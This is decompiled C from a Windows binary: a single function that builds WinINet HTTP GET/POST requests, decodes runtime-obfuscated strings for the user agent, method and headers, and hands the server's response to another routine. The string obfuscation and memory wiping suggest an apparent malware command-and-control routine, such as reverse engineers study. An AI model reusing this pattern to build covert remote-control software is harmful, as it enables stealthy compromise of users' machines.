int __cdecl sub_1024CF20(int a1, wchar_t *lpszObjectName, CHAR *lpOptional, int a4)
{
  __int16 *v5; // eax
  __int16 *v6; // esi
  char *v7; // ecx
  __int16 v8; // ax
  const char *v9; // eax
  char *v10; // esi
  int v11; // ebx
  char *v12; // ecx
  __int16 v13; // ax
  LPCWSTR v14; // ecx
  int v15; // eax
  const WCHAR *v16; // edx
  int v17; // edx
  char *i; // esi
  LPCWSTR v19; // ebx
  int v20; // esi
  const WCHAR *v21; // eax
  int v22; // esi
  int v23; // ecx
  const WCHAR *v24; // edx
  const WCHAR *v25; // ebx
  WCHAR v26; // ax
  const WCHAR *v27; // ebx
  signed int v28; // edx
  const WCHAR *v29; // esi
  WCHAR v30; // ax
  char *v31; // esi
  void *v32; // ebx
  const char *v33; // eax
  WCHAR *v34; // edi
  const char *v35; // esi
  char *v36; // ebx
  DWORD v37; // esi
  const char *v38; // eax
  const char *v39; // eax
  WCHAR *v40; // edi
  const char *v41; // ecx
  const char *v42; // edx
  __int16 v43; // ax
  WCHAR *v44; // ecx
  __int16 v45; // ax
  int v46; // ebx
  void *v47; // edi
  _BYTE *v48; // eax
  _BYTE *v49; // esi
  char *v50; // edx
  DWORD v51; // eax
  DWORD v52; // ecx
  char *v53; // edx
  unsigned int v54; // ecx
  __int16 *v55; // esi
  __int16 *v56; // ecx
  __int16 v57; // ax
  DWORD v58; // esi
  char *v59; // ecx
  __int16 v60; // ax
  char *v61; // ecx
  __int16 v62; // ax
  char *v63; // ecx
  __int16 v64; // ax
  char Buffer[12]; // [esp+8h] [ebp-4Ch] BYREF
  LPCWSTR lpszAcceptTypes[2]; // [esp+14h] [ebp-40h] BYREF
  int v68; // [esp+1Ch] [ebp-38h] BYREF
  int v69; // [esp+20h] [ebp-34h] BYREF
  int v70; // [esp+24h] [ebp-30h] BYREF
  DWORD dwBufferLength; // [esp+28h] [ebp-2Ch] BYREF
  int v72; // [esp+2Ch] [ebp-28h]
  HINTERNET hInternet; // [esp+30h] [ebp-24h]
  DWORD dwFlags; // [esp+34h] [ebp-20h]
  HINTERNET hConnect; // [esp+38h] [ebp-1Ch]
  DWORD dwNumberOfBytesRead; // [esp+3Ch] [ebp-18h] BYREF
  INTERNET_PORT nServerPort[2]; // [esp+40h] [ebp-14h]
  HINTERNET hRequest; // [esp+44h] [ebp-10h]
  LPCWSTR lpszServerName; // [esp+48h] [ebp-Ch]
  DWORD dwNumberOfBytesAvailable; // [esp+4Ch] [ebp-8h] BYREF
  char *v81; // [esp+50h] [ebp-4h]
  LPCWSTR lpszObjectNamea; // [esp+60h] [ebp+Ch]
  const WCHAR *lpszObjectNameb; // [esp+60h] [ebp+Ch]

  v72 = 1;
  if ( lpszObjectName != nullptr && (a1 != 1 || lpOptional != nullptr) )
  {
    hInternet = nullptr;
    hConnect = nullptr;
    hRequest = nullptr;
    if ( byte_103D7430 != 0 )
      sub_1023D330(0, (int)"x", aZ_3);
    if ( byte_103D7430 != 0 )
    {
      sub_1023D330(0, (int)"x", "^lui)N_E!");
      if ( byte_103D7430 != 0 )
      {
        sub_1023D390(0, "x", (__int16 *)lpszObjectName);
        if ( byte_103D7430 != 0 )
          sub_1023D330(0, (int)"x", "Ihol3");
      }
    }
    if ( byte_103D7430 != 0 )
    {
      v5 = (__int16 *)sub_1023A870(lpOptional);
      v6 = v5;
      if ( byte_103D7430 != 0 )
        sub_1023D390(0, "x", v5);
      if ( v6 != nullptr )
      {
        v7 = (char *)v6;
        do
        {
          v8 = *(_WORD *)v7;
          v7 += 2;
        }
        while ( v8 != 0 );
        memset(v6, 0, 2 * ((v7 - (char *)(v6 + 1)) >> 1));
        free(v6);
      }
    }
    lpszAcceptTypes[0] = L"*/*";
    lpszAcceptTypes[1] = nullptr;
    lpszServerName = (LPCWSTR)7;
    dwFlags = 0;
    v9 = sub_1023AB30("e}o}z!\"&");
    v10 = (char *)v9;
    if ( v9 == nullptr )
      return v72;
    v11 = 80;
    if ( wcsstr(lpszObjectName, (const wchar_t *)v9) == lpszObjectName )
    {
      lpszServerName = (LPCWSTR)8;
      v11 = 443;
      dwFlags = 0x800000;
    }
    v12 = v10;
    do
    {
      v13 = *(_WORD *)v12;
      v12 += 2;
    }
    while ( v13 != 0 );
    memset(v10, 0, 2 * ((v12 - (v10 + 2)) >> 1));
    free(v10);
    v14 = lpszServerName;
    do
    {
      v15 = lpszObjectName[(_DWORD)v14 + 1];
      v16 = v14;
      v14 = (LPCWSTR)((char *)v14 + 1);
      lpszObjectNamea = v16;
    }
    while ( v15 != 47 && v15 != 58 && (_WORD)v15 != 0 );
    *(_DWORD *)nServerPort = 0;
    if ( v15 == 58 )
    {
      v17 = lpszObjectName[(_DWORD)v14 + 1];
      for ( i = (char *)v14 + 1; v17 != 47; v17 = lpszObjectName[(_DWORD)i++ + 1] )
      {
        if ( (_WORD)v17 == 0 )
          break;
        if ( (unsigned __int8)(v17 - 48) <= 9u )
          *(_DWORD *)nServerPort = (char)v17 + 10 * *(_DWORD *)nServerPort - 48;
      }
      v16 = lpszObjectNamea;
      v81 = i - 1;
      if ( i != (char *)1 )
      {
LABEL_36:
        v19 = lpszServerName;
        v20 = (char *)v16 - (char *)lpszServerName;
        v21 = (const WCHAR *)calloc((char *)v16 - (char *)lpszServerName + 2, 2u);
        lpszServerName = v21;
        if ( v21 == nullptr )
          return v72;
        v22 = v20 + 1;
        v23 = 0;
        if ( v22 > 0 )
        {
          v24 = &lpszObjectName[(_DWORD)v19];
          v25 = v21;
          do
          {
            v26 = *v24++;
            v25[v23++] = v26;
          }
          while ( v23 < v22 );
        }
        v27 = (const WCHAR *)calloc(wcslen(lpszObjectName) - (_DWORD)lpszObjectNamea + 1, 2u);
        lpszObjectNameb = v27;
        if ( v27 != nullptr )
        {
          v28 = 0;
          if ( (int)(wcslen(lpszObjectName) - (_DWORD)v81) > 0 )
          {
            v29 = &lpszObjectName[(_DWORD)(v81 + 1)];
            do
            {
              v30 = *v29++;
              v27[v28++] = v30;
              v27 = lpszObjectNameb;
            }
            while ( v28 < (int)(wcslen(lpszObjectName) - (_DWORD)v81) );
          }
          v31 = (char *)sub_1023AB30(aFYZ);
          v81 = v31;
          if ( v31 != nullptr )
          {
            dwBufferLength = 12;
            InternetQueryOptionA(nullptr, 0x26u, Buffer, &dwBufferLength);
            v32 = InternetOpenW((LPCWSTR)v31, 0, nullptr, nullptr, 0);
            hInternet = v32;
            v70 = a4;
            InternetSetOptionW(v32, 2u, &v70, 4u);
            v69 = a4;
            InternetSetOptionW(v32, 6u, &v69, 4u);
            v68 = a4;
            InternetSetOptionW(v32, 5u, &v68, 4u);
            if ( v32 != nullptr )
            {
              if ( byte_103D7430 != 0 )
                sub_1023D330(0, (int)"x", aByCl);
              hConnect = InternetConnectW(v32, lpszServerName, nServerPort[0], nullptr, nullptr, 3u, 0, 1u);
              if ( hConnect != nullptr )
              {
                if ( byte_103D7430 != 0 )
                  sub_1023D330(0, (int)"x", aNfuclxyl_0);
                if ( a1 == 1 )
                {
                  v33 = "]FHY";
                  goto LABEL_55;
                }
                if ( a1 == 0 )
                {
                  v33 = "JLO";
LABEL_55:
                  v34 = (WCHAR *)lpszObjectNameb;
                  v35 = sub_1023AB30(v33);
                  *(_DWORD *)nServerPort = v35;
                  v36 = (char *)v35;
                  if ( v35 == nullptr )
                    goto LABEL_109;
                  hRequest = HttpOpenRequestW(
                               hConnect,
                               (LPCWSTR)v35,
                               lpszObjectNameb,
                               nullptr,
                               nullptr,
                               lpszAcceptTypes,
                               dwFlags,
                               0);
                  if ( hRequest == nullptr )
                    goto LABEL_109;
                  if ( byte_103D7430 != 0 )
                    sub_1023D330(0, (int)"x", aByCl_0);
                  if ( lpOptional != nullptr )
                    v37 = strlen(lpOptional);
                  else
                    v37 = 0;
                  v38 = "Nfuyluy$oty~7)ohqo\"ywl`uQ{Gc)lwzci3;<UiQg";
                  if ( a1 != 1 )
                    v38 = "Nfuyluy$oty~7)ohqo\"ywl`uQ{Gc";
                  v39 = sub_1023AB30(v38);
                  v36 = *(char **)nServerPort;
                  v40 = (WCHAR *)v39;
                  if ( v39 != nullptr )
                  {
                    v41 = v39;
                    v42 = v39 + 2;
                    do
                    {
                      v43 = *(_WORD *)v41;
                      v41 += 2;
                    }
                    while ( v43 != 0 );
                    HttpSendRequestW(hRequest, v40, (v41 - v42) >> 1, lpOptional, v37);
                    v44 = v40;
                    do
                      v45 = *v44++;
                    while ( v45 != 0 );
                    memset(v40, 0, 2 * (v44 - (v40 + 1)));
                    free(v40);
                    v46 = 0;
                    v47 = calloc(1u, 1u);
                    dwFlags = *(_DWORD *)nServerPort;
                    if ( v47 != nullptr )
                    {
                      while ( 1 )
                      {
                        if ( byte_103D7430 != 0 )
                          sub_1023D330(0, (int)"x", "Jloy`uj)ihzkbghh'");
                        if ( !InternetQueryDataAvailable(hRequest, &dwNumberOfBytesAvailable, 0, 0)
                          || dwNumberOfBytesAvailable == 0 )
                        {
                          break;
                        }
                        v72 = 0;
                        if ( a1 == 0 )
                          goto LABEL_102;
                        dwNumberOfBytesRead = 0;
                        v48 = malloc(dwNumberOfBytesAvailable + 1);
                        v49 = v48;
                        if ( v48 != nullptr )
                        {
                          v48[dwNumberOfBytesAvailable] = 0;
                          if ( InternetReadFile(hRequest, v48, dwNumberOfBytesAvailable, &dwNumberOfBytesRead) )
                          {
                            v50 = (char *)realloc(v47, v46 + dwNumberOfBytesRead + 1);
                            if ( v50 != nullptr )
                            {
                              v51 = dwNumberOfBytesRead;
                              v52 = 0;
                              v47 = v50;
                              if ( dwNumberOfBytesRead != 0 )
                              {
                                v53 = &v50[v46];
                                do
                                {
                                  v53[v52] = v49[v52];
                                  ++v52;
                                  v51 = dwNumberOfBytesRead;
                                }
                                while ( v52 < dwNumberOfBytesRead );
                              }
                              v46 += v51;
                            }
                            else if ( v47 != nullptr )
                            {
                              memset(v47, 0, strlen((const char *)v47));
                              free(v47);
                              v47 = nullptr;
                            }
                          }
                          memset(v49, 0, dwNumberOfBytesAvailable + 1);
                          memset(v49, 0, strlen(v49));
                          free(v49);
                        }
                        if ( dwNumberOfBytesAvailable == 0 )
                          goto LABEL_89;
                      }
                      if ( byte_103D7430 != 0 )
                        sub_1023D330(0, (int)"x", aCf);
LABEL_89:
                      if ( v47 != nullptr )
                        *((_BYTE *)v47 + v46) = 0;
                      if ( v46 != 0 )
                      {
                        v54 = v47 != nullptr ? strlen((const char *)v47) : 0;
                        v55 = sub_10239010((int)v47, v54 + 1);
                        if ( v55 != nullptr )
                        {
                          if ( byte_103D7430 != 0 )
                          {
                            sub_1023D330(0, (int)"x", aLxhMhm);
                            if ( byte_103D7430 != 0 )
                              sub_1023D390(0, "x", v55);
                          }
                          sub_1024DB80(v55);
                          v56 = v55;
                          do
                            v57 = *v56++;
                          while ( v57 != 0 );
                          memset(v55, 0, 2 * (v56 - (v55 + 1)));
                          free(v55);
                        }
                      }
LABEL_102:
                      v58 = *(_DWORD *)nServerPort;
                      v36 = *(char **)nServerPort;
                      if ( v47 != nullptr )
                      {
                        memset(v47, 0, strlen((const char *)v47));
                        free(v47);
                        v36 = (char *)v58;
                      }
                    }
                    else
                    {
                      v36 = (char *)dwFlags;
                    }
                  }
LABEL_108:
                  v34 = (WCHAR *)lpszObjectNameb;
LABEL_109:
                  v31 = v81;
                  goto LABEL_110;
                }
              }
            }
            v36 = nullptr;
            goto LABEL_108;
          }
          v34 = (WCHAR *)lpszObjectNameb;
          v36 = nullptr;
        }
        else
        {
          v34 = nullptr;
          v36 = nullptr;
          v31 = nullptr;
        }
LABEL_110:
        memset((void *)lpszServerName, 0, 2 * wcslen(lpszServerName));
        free((void *)lpszServerName);
        if ( v34 != nullptr )
        {
          v59 = (char *)v34;
          do
          {
            v60 = *(_WORD *)v59;
            v59 += 2;
          }
          while ( v60 != 0 );
          memset(v34, 0, 2 * ((v59 - (char *)(v34 + 1)) >> 1));
          free(v34);
        }
        if ( v31 != nullptr )
        {
          v61 = v31;
          do
          {
            v62 = *(_WORD *)v61;
            v61 += 2;
          }
          while ( v62 != 0 );
          memset(v31, 0, 2 * ((v61 - (v31 + 2)) >> 1));
          free(v31);
        }
        if ( v36 != nullptr )
        {
          v63 = v36;
          do
          {
            v64 = *(_WORD *)v63;
            v63 += 2;
          }
          while ( v64 != 0 );
          memset(v36, 0, 2 * ((v63 - (v36 + 2)) >> 1));
          free(v36);
        }
        if ( hRequest != nullptr )
          InternetCloseHandle(hRequest);
        if ( hConnect != nullptr )
          InternetCloseHandle(hConnect);
        if ( hInternet != nullptr )
          InternetCloseHandle(hInternet);
        return v72;
      }
    }
    else
    {
      *(_DWORD *)nServerPort = v11;
      lpszObjectNamea = v16;
    }
    v81 = (char *)v16;
    goto LABEL_36;
  }
  return 1;
}
